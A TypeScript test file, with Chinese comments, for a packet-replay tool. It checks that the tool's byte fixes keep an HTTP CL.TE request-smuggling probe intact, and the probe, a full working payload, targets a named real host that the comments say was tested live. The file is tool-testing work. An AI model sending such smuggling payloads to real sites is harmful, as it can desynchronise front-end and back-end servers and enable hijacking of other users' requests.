// ============================================================================
// reuseSmuggleBytes.test.ts —— 复用连接发送字节管线的行为级验证（2026-12-29）
// ============================================================================
// 背景（GF-178 CL.TE 联调）：用户把 gf178_clte_verify.py 的探测包贴进数据包重放，
// 标记复用连接后发送，无法复现走私。本测试把「GUI 发送前的全部字节变换」走一遍，
// 用纯 JS 模拟"前端按 CL 收体 / 后端按 TE 提前结束"的 CL.TE 去同步后端视角，
// 验证变换后的字节**仍然是一个完整可走私的载荷**。
//
// 变换链（与 sendReuseSequence 实际顺序一致，2026-12-29 起）：
//   1. normalizeReuseWireCRLF —— 行尾归一成 CRLF（★新：粘贴创建的 LF 包此前原样发出，
//      LF-only 的 chunked 块帧被严格后端拒绝 ⇒ 走私复现不出来；本次联调的根因之一）
//   2. fixReusePacketBytes({ connClose: true, contentLength: true })（重放模块全局开关默认开）
//   3. ensureReplayRequestTerminated（补全末尾终止空行；实现在 ReplayHTTP.vue 内、位于
//      文本→字节补丁阶段，先于上面两步 —— 本测试按同一语义复刻）
//
// 2026-12-29 实测数字（旧）：connClose 连夹带头的 close 也改写，CL 88 → 93。
// 2027-01-01 修复：connClose 只改请求头块，body（夹带请求）逐字节保留 —— 夹带请求的
// Connection: close 是走私验证信号（实测 bas.cninfo.com.cn：close 版同连接回 2 个响应后连接
// 即被关；keep-alive 版信号消失）。此前 GUI 把它改成 keep-alive，脚本验得出而 GUI 验不出。
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { fixReusePacketBytes, normalizeReuseWireCRLF, latin1Text, latin1Bytes } from '../src/components/js/utils/packetByteView.ts'

// ── 与 ReplayHTTP.vue ensureReplayRequestTerminated 保持一致的副本（仅测试用）──
function ensureReplayRequestTerminated(text: string): string {
  if (!text || /(\r?\n)\r?\n$/.test(text)) return text
  const nl: string = text.includes('\r\n') ? '\r\n' : '\n'
  const sepIdx: number = text.indexOf(nl + nl)
  const header: string = sepIdx !== -1 ? text.slice(0, sepIdx) : text
  const hasBodyFraming: boolean = /^(content-length|transfer-encoding)\s*:/im.test(header)
  if (!hasBodyFraming) return text + nl + nl
  const esc: string = nl.replace(/\n/g, '\\n').replace(/\r/g, '\\r')
  const smuggleTail: RegExp = new RegExp('0' + esc + esc + '[A-Z]+ \\S+ HTTP/', 'i')
  if (/^transfer-encoding\s*:[^\n]*chunked/im.test(header) && smuggleTail.test(text)) return text + nl + nl
  return text
}

/** 用户贴进 GUI 的探测包（与 gf178_clte_verify.py --echo-probe 同构，CL: 88） */
const USER_PACKET_CRLF = [
  'POST / HTTP/1.1',
  'Host: bas.cninfo.com.cn',
  'User-Agent: Mozilla/5.0',
  'Accept: */*',
  'Content-Type: application/x-www-form-urlencoded',
  'Content-Length: 88',
  'Transfer-Encoding: chunked',
  'Connection: keep-alive',
  '',
  '0',
  '',
  'GET /api/base/zzsmug123456 HTTP/1.1',
  'Host: bas.cninfo.com.cn',
  'Connection: close',
].join('\r\n')

const SMUGGLED_INTACT = 'GET /api/base/zzsmug123456 HTTP/1.1\r\nHost: bas.cninfo.com.cn\r\nConnection: close\r\n\r\n'

/** 模拟"存在 CL.TE 去同步的链路"：前端按 CL 截 body 整体转发，后端按 chunked 提前结束，
 *  剩余字节被当作第二个请求。返回第二个请求（走私载荷），解析失败返回 null。 */
function backendSmuggledRequest(wire: Uint8Array): string | null {
  const text = latin1Text(wire)
  const sep = text.indexOf('\r\n\r\n')
  if (sep < 0) return null
  const header = text.slice(0, sep)
  const clM = header.match(/content-length:\s*(\d+)/i)
  const te = /transfer-encoding:\s*chunked/i.test(header)
  if (!clM || !te) return null
  const body = text.slice(sep + 4, sep + 4 + Number(clM[1])) // 前端按 CL 转发的 body
  // 后端按 chunked 解析（要求严格 CRLF 帧，模拟 nginx/网关的严格解析）
  let pos = 0
  while (true) {
    const le = body.indexOf('\r\n', pos)
    if (le < 0) return null // chunk-size 行不完整
    const size = parseInt(body.slice(pos, le).split(';')[0], 16)
    if (Number.isNaN(size)) return null
    pos = le + 2
    if (size === 0) {
      // 终止块 = "0\r\n\r\n"：尺寸行之后还有 1 个 CRLF 属于 chunked 帧，不算走私载荷
      if (body.slice(pos, pos + 2) === '\r\n') pos += 2
      break
    }
    pos += size + 2
    if (pos > body.length) return null
  }
  return body.slice(pos) // 终止块之后的所有字节 = 被走私的第二个请求
}

function runPipeline(rawText: string, opts: { requestBinary?: boolean } = {}): { wire: string; smuggled: string | null } {
  const afterEnsure = ensureReplayRequestTerminated(rawText)
  let bytes = latin1Bytes(afterEnsure)
  if (!opts.requestBinary) {
    const crlf = normalizeReuseWireCRLF(bytes)
    if (crlf.changed) bytes = crlf.bytes
  }
  const wireBytes = fixReusePacketBytes(bytes, { connClose: true, contentLength: true })
  const wire = latin1Text(wireBytes)
  return { wire, smuggled: backendSmuggledRequest(wireBytes) }
}

test('CRLF 包：管线修正后仍是完整 CL.TE 走私载荷，夹带请求逐字节不变（CL 88 不变）', () => {
  const { wire, smuggled } = runPipeline(USER_PACKET_CRLF)
  // 修正链：补终止空行（body 84→88）；请求头本就是 keep-alive、CL 与 body 一致 ⇒ 其余不动
  assert.match(wire, /Content-Length: 88\r\n/i)
  assert.match(wire, /0\r\n\r\nGET \/api\/base\/zzsmug123456 HTTP\/1\.1\r\n/i)
  assert.ok(smuggled !== null, '后端视角必须解析出被走私的第二个请求')
  // 走私请求必须与用户写的逐字节相同（含 Connection: close 验证信号），网关才能独立处理它
  assert.equal(smuggled, SMUGGLED_INTACT)
})

test('CRLF 包（来自抓包、末尾已带终止空行）：管线不改任何字节', () => {
  const captured = USER_PACKET_CRLF + '\r\n\r\n' // 抓包来的包末尾已有完整终止空行
  const { wire, smuggled } = runPipeline(captured)
  assert.match(wire, /Content-Length: 88\r\n/i)
  assert.ok(smuggled !== null && smuggled.endsWith('\r\n\r\n'), '走私请求必须以空行完整结尾')
  assert.equal(smuggled, SMUGGLED_INTACT)
})

test('★LF 包（粘贴创建，换行是 \\n）：发送前必须归一成 CRLF，否则严格后端解析不出走私请求', () => {
  const lfPacket = USER_PACKET_CRLF.replace(/\r\n/g, '\n')
  const { wire, smuggled } = runPipeline(lfPacket)
  // 2026-12-29 修复前：管线不做行尾归一，LF 原样发出，"0\n\n" 终止块在严格 CRLF 后端视角
  // 解析不出第二个请求（本测试修复前为红，已实测）——与"GUI 复现不出走私、脚本可以"吻合。
  assert.ok(wire.includes('\r\n'), 'LF 包必须被归一成 CRLF 再发送')
  assert.ok(!wire.replace(/\r\n/g, '').includes('\n'), '归一后不得残留裸 LF')
  assert.equal(smuggled, SMUGGLED_INTACT, '归一后走私载荷必须完整可解析且内容不变')
})

test('二进制报文（含 NUL）：行尾归一必须跳过，原样保留字节', () => {
  const bin = new Uint8Array([0x50, 0x4f, 0x53, 0x54, 0x20, 0x2f, 0x0a, 0x00, 0x0a, 0xff])
  const r = normalizeReuseWireCRLF(bin)
  assert.equal(r.changed, false)
  assert.equal(r.bytes, bin)
})
